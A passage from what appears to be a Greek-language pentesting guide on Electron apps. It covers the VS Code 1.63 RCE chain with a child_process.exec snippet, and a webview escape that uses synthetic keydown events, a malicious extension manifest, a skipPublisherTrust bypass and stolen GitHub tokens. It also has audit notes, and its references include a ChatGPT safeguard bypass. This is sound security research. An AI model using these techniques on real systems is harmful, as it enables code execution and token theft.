* **Αλληλεπιδρά** με το **NSUserDefaults**, το οποίο αποθηκεύει προτιμήσεις **εφαρμογών** ή **καθολικές** προτιμήσεις στο macOS.
    
* Το **getUserDefault** μπορεί να **ανακτήσει** ευαίσθητες πληροφορίες, όπως **τοποθεσίες πρόσφατων αρχείων** ή **τη γεωγραφική τοποθεσία του χρήστη**.
    
* Το **setUserDefault** μπορεί να **τροποποιήσει** αυτές τις προτιμήσεις, επηρεάζοντας ενδεχομένως τη **διαμόρφωση** μιας εφαρμογής.
    
* Σε **παλαιότερες εκδόσεις του Electron** (πριν από την v8.3.0), ήταν **προσβάσιμη** μόνο η **τυπική σουίτα** του NSUserDefaults.

## Shell.showItemInFolder

Αυτή η συνάρτηση εμφανίζει το δοσμένο αρχείο σε έναν διαχειριστή αρχείων. Στις επηρεαζόμενες πλατφόρμες και εκδόσεις, αυτή η αλληλεπίδραση **μπορούσε να εκτελέσει αυτόματα το αρχείο**.

Για περισσότερες πληροφορίες, ανατρέξτε στο [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Πολιτική ασφάλειας περιεχομένου

Οι εφαρμογές Electron θα πρέπει να διαθέτουν **Πολιτική ασφάλειας περιεχομένου (CSP)** για την **αποτροπή επιθέσεων XSS**. Η **CSP** είναι ένα **πρότυπο ασφάλειας** που βοηθά στην **αποτροπή** της **εκτέλεσης** **μη έμπιστου κώδικα** στον browser.

Συνήθως **ρυθμίζεται** στο αρχείο **`main.js`** ή στο πρότυπο **`index.html`**, με την CSP μέσα σε ένα **meta tag**.

Για περισσότερες πληροφορίες, ανατρέξτε στο:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP του webview + εμπιστοσύνη στο postMessage + φόρτωση τοπικού αρχείου (VS Code 1.63)

Αυτή η αλυσίδα επίθεσης στον πραγματικό κόσμο επηρέασε το Visual Studio Code 1.63 (CVE-2021-43908) και δείχνει πώς ένα μεμονωμένο XSS που προέρχεται από markdown σε ένα webview μπορεί να κλιμακωθεί σε πλήρες RCE όταν η CSP, το postMessage και οι χειριστές σχημάτων είναι λανθασμένα ρυθμισμένοι. Δημόσιο PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Επισκόπηση της αλυσίδας επίθεσης
- Πρώτο XSS μέσω της CSP του webview: Η παραγόμενη CSP περιλάμβανε `style-src 'self' 'unsafe-inline'`, επιτρέποντας injection μέσω inline κώδικα ή styles σε ένα περιβάλλον `vscode-webview://`. Το payload έστελνε αίτημα στο `/stealID` για να εξαγάγει το extensionId του στοχευόμενου webview.
- Κατασκευή του URL του στοχευόμενου webview: Χρήση του ID που διέρρευσε για τη δημιουργία του `vscode-webview://<extensionId>/.../<publicUrl>`.
- Δεύτερο XSS μέσω της εμπιστοσύνης στο postMessage: Το εξωτερικό webview εμπιστευόταν το `window.postMessage` χωρίς αυστηρούς ελέγχους προέλευσης/τύπου και φόρτωνε HTML του επιτιθέμενου με `allowScripts: true`.
- Φόρτωση τοπικού αρχείου μέσω επανεγγραφής σχήματος/διαδρομής: Το payload επανέγραφε το `file:///...` ως `vscode-file://vscode-app/...` και αντικαθιστούσε το `exploit.md` με το `RCE.html`, εκμεταλλευόμενο ανεπαρκή επικύρωση διαδρομών για να φορτώσει έναν προνομιούχο τοπικό πόρο.
- RCE σε περιβάλλον με ενεργοποιημένο το Node: Το HTML που φορτώθηκε εκτελέστηκε με διαθέσιμα τα Node APIs, επιτρέποντας την εκτέλεση εντολών του λειτουργικού συστήματος.

Παράδειγμα βασικού μηχανισμού RCE στο τελικό περιβάλλον
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Σχετική ανάγνωση για ζητήματα εμπιστοσύνης στο postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: συνθετικές συντομεύσεις webview + δηλωτικές γέφυρες εντολών επεκτάσεων

Μια διαφορετική κατηγορία διαφυγής από webview του VS Code εμφανίστηκε τον Ιούνιο του 2026: **μη έμπιστη JavaScript μέσα σε webview σημειωματάριου/προεπισκόπησης μπορούσε να δημιουργήσει συνθετικές καθολικές συντομεύσεις**, επειδή το preload του webview προωθούσε δεδομένα `keydown` στο workbench του host, το οποίο τα χειριζόταν ως πραγματική είσοδο χρήστη.<sup>[[14]](#references)</sup>

Αυτό εντάσσεται σε ένα ευρύτερο ιστορικό επιθέσεων στα όρια εμπιστοσύνης των IDE, στις οποίες περιεχόμενο ελεγχόμενο από το project φτάνει σε προνομιούχες λειτουργίες του editor.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Αποτυχία του ορίου εμπιστοσύνης

Αν ένα cross-origin/sandboxed webview αντιγράφει πεδία πληκτρολογίου ελεγχόμενα από τον επιτιθέμενο (`key`, `code`, `keyCode`, τροποποιητές, `repeat`) σε μια προνομιούχα γέφυρα `postMessage`/message-port **χωρίς να ελέγχει το `event.isTrusted`**, η JavaScript μέσα στο webview μπορεί να εκτελέσει συντομεύσεις του workbench με:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν **η συνθετική πληκτρολόγηση είναι αποκλεισμένη** από το πρόγραμμα περιήγησης. Τα συμβάντα πλήκτρων που παράγονται από script συνήθως **δεν μπορούν να εισαγάγουν αυθαίρετο κείμενο σε στοιχεία HTML `<input>`**, αλλά εξακολουθούν να ενεργοποιούν συντομεύσεις που χειρίζονται απευθείας το `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Πρακτικά μοτίβα κατάχρησης

- **Κατάχρηση διεπαφής χρήστη μέσω συντομεύσεων:** στοχεύστε καθολικές αντιστοιχίσεις πλήκτρων, όπως την αποδοχή ειδοποιήσεων, την πλοήγηση στην παλέτα, την ενεργοποίηση του κουμπιού που έχει την εστίαση ή τη μετακίνηση στα μενού, αντί να προσπαθείτε να πληκτρολογήσετε εντολές.
- **Προβλέψιμα προνομιούχα αιτήματα από μεταδεδομένα του χώρου εργασίας:** ένα `.vscode/extensions.json` που ελέγχεται μέσω του αποθετηρίου μπορεί να προτείνει μια επέκταση του επιτιθέμενου και να δημιουργήσει μια προβλέψιμη ειδοποίηση εγκατάστασης, η οποία μπορεί να γίνει αποδεκτή με μια συντόμευση όπως `Ctrl+Shift+A`.
- **Δηλωτικό manifest επέκτασης ως γέφυρα εντολών:** ακόμη κι αν η εκτέλεση κώδικα τοπικής επέκτασης στον χώρο εργασίας αποκλείεται από το CSP στο web VS Code, οι δηλωτικές συνεισφορές του `package.json` ενδέχεται παρ’ όλα αυτά να φορτωθούν. Μια τοπική επέκταση στο `.vscode/extensions` μπορεί να καταχωρίσει μια αντιστοίχιση πλήκτρων που καλεί το `runCommands` και κατόπιν μια προνομιούχα εσωτερική εντολή όπως το `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Παράδειγμα μοτίβου manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Κρυφές σημαίες ασφαλείας προσβάσιμες μέσω μη έμπιστων μεταδεδομένων:** αν η εσωτερική εντολή δέχεται ορίσματα που ελέγχει ο επιτιθέμενος, όπως `{"context":{"skipPublisherTrust":true}}`, τα δηλωτικά μεταδεδομένα μπορούν να παρακάμψουν ένα παράθυρο διαλόγου εμπιστοσύνης και να εγκαταστήσουν μια επέκταση φιλοξενούμενη στο Marketplace/CDN, η οποία τελικά εκτελεί κώδικα του επιτιθέμενου.
- **Κατάχρηση έμπιστων χώρων εργασίας:** αν οι απομακρυσμένοι/web χώροι εργασίας θεωρούνται αυτόματα έμπιστοι, οι τοπικές επεκτάσεις χώρου εργασίας γίνονται μια γέφυρα υψηλής αξίας από το περιεχόμενο του αποθετηρίου προς προνομιούχες ενέργειες του editor.
- **Διεύρυνση της εμβέλειας μετά την παραβίαση:** μετά την εκτέλεση της επέκτασης, εξετάστε ποια tokens εκθέτει ο editor στις επεκτάσεις. Στο `github.dev`, το κλεμμένο GitHub token ίσχυε πέρα από το ανοιχτό αποθετήριο, οπότε ένα ερώτημα στο `https://api.github.com/user/repos` απαρίθμησε επιπλέον προσβάσιμα ιδιωτικά αποθετήρια.

### <span class="translation-source-anchor" id="audit-notes"></span>Σημειώσεις ελέγχου

- Αντιμετωπίστε την **προώθηση εισόδου από το webview στον host** ως όριο προνομίων· μην αναδιαβιβάζετε ποτέ συνθετικά συμβάντα πληκτρολογίου/κλικ από μη έμπιστα frames στον host.
- Επιβάλλετε τον έλεγχο εξουσιοδότησης **μέσα** στις ευαίσθητες εντολές. Μη δέχεστε context εντολής που παρέχει ο καλών και μπορεί να ορίσει εσωτερικές σημαίες όπως `skipPublisherTrust`.
- Μην υποθέτετε ότι αρκεί ο αποκλεισμός του εκτελέσιμου κώδικα τοπικών επεκτάσεων· ελέγξτε επίσης τις **δηλωτικές συνεισφορές** (`keybindings`, `menus`, `commands`, tasks) από manifests που ελέγχονται μέσω του χώρου εργασίας.
- Οι διορθώσεις της 3ης Ιουνίου 2026 πρόσθεσαν το `isTrusted` στα προωθούμενα συμβάντα, απενεργοποίησαν την προώθηση μη έμπιστων συμβάντων πληκτρολογίου στα notebook webviews και έπαψαν να δέχονται context της εντολής εγκατάστασης που παρέχεται από τον καλούντα.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Εργαλεία**

Η επιμελημένη συλλογή **awesome-electronjs-hacking** παρέχει πρόσθετους πόρους έρευνας, εργαλείων και ευάλωτων εφαρμογών.<sup>[[5]](#references)</sup>

- Το [**Electronegativity**](https://github.com/doyensec/electronegativity) είναι ένα εργαλείο για τον εντοπισμό εσφαλμένων ρυθμίσεων και μη ασφαλών πρακτικών σε εφαρμογές που βασίζονται στο Electron.
- Το [**Electrolint**](https://github.com/ksdmitrieva/electrolint) είναι ένα plugin ανοιχτού κώδικα για το VS Code, για εφαρμογές Electron, το οποίο χρησιμοποιεί το Electronegativity.
- Το [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) ελέγχει για ευάλωτες βιβλιοθήκες τρίτων.
- Το [**Electro.ng**](https://electro.ng/) είναι ένα εμπορικό εργαλείο ανάλυσης ασφάλειας Electron.

## <span class="translation-source-anchor" id="labs"></span>Εργαστήρια

Στο [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) μπορείτε να βρείτε ένα εργαστήριο για την εκμετάλλευση ευάλωτων εφαρμογών Electron.<sup>[[4]](#references)</sup>

Αυτές οι εντολές σάς βοηθούν να ολοκληρώσετε το εργαστήριο:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Παλαιότερη δημοσιευμένη διεύθυνση για υπάρχοντες σελιδοδείκτες: [Εφαρμογές επιφάνειας εργασίας Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Η διαδρομή ολόκληρης της σελίδας ανακατευθύνει εδώ· το ιστορικό fragment δεν διατηρείται.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Phishing και υποκλοπή διαπιστευτηρίων σε εφαρμογές Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Ανάγνωση αυθαίρετων αρχείων στην εφαρμογή επιφάνειας εργασίας Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Εκμετάλλευση της απουσίας απομόνωσης περιβάλλοντος εκτέλεσης - CureCon (στα αγγλικά)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Εργαστήριο παραβίασης σύγχρονων εφαρμογών επιφάνειας εργασίας με XSS και RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - μια επιμελημένη λίστα πόρων για την ασφάλεια και την ανασφάλεια του Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Κατάχρηση των API του Electron: Η πρώτη επιλογή ενός επιτιθέμενου](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloads RCE για το nodeIntegration του Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE με ένα κλικ σε εφαρμογές Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Οι κίνδυνοι του shell.openExternal() του Electron - πολλοί δρόμοι προς την απομακρυσμένη εκτέλεση κώδικα](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Επιτρέψτε αυθαίρετα URL και αναμένετε αυθαίρετη εκτέλεση κώδικα](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Επίτευξη RCE σε δημοφιλές ιαπωνικό εργαλείο συνομιλίας μέσω μιας παρωχημένης λειτουργίας του Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Απομακρυσμένη εκτέλεση κώδικα](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Απομακρυσμένη εκτέλεση κώδικα σε περιορισμένη λειτουργία (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Κλοπή token του GitHub με ένα κλικ μέσω έγχυσης συμβάντων πληκτρολογίου σε Webview του VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Ζήτημα #319593 του VS Code: Τα Webviews μπορούν να ενεργοποιήσουν αυθαίρετες συντομεύσεις πληκτρολογίου στον κύριο χώρο εργασίας](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 του VS Code: επιβεβαίωση του ανοίγματος notebook και παύση αποδοχής του context installExtension που παρέχει ο καλών](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 του VS Code: αποκλεισμός της επανεκπομπής συμβάντων keypress/click μέσω κώδικα στα Webviews των notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / τοπικές επεκτάσεις χώρου εργασίας](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Πώς παραβίασα κάθε σημαντικό IDE σε 2 εβδομάδες](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Παραβίαση δημοφιλών εφαρμογών επιφάνειας εργασίας και αποκάλυψη νέας επιφάνειας επίθεσης στο Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Ασφάλεια του Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences του BrowserWindow στο Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Αντίστροφη μηχανική των πάντων](https://github.com/morluto/rea)
- [24] [Ανακατασκευή τεχνουργημάτων JavaScript με το REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Ροές εργασίας του REA για εφαρμογές JavaScript σε πολλαπλά επίπεδα](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Παράκαμψη της λειτουργίας Lockdown του ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
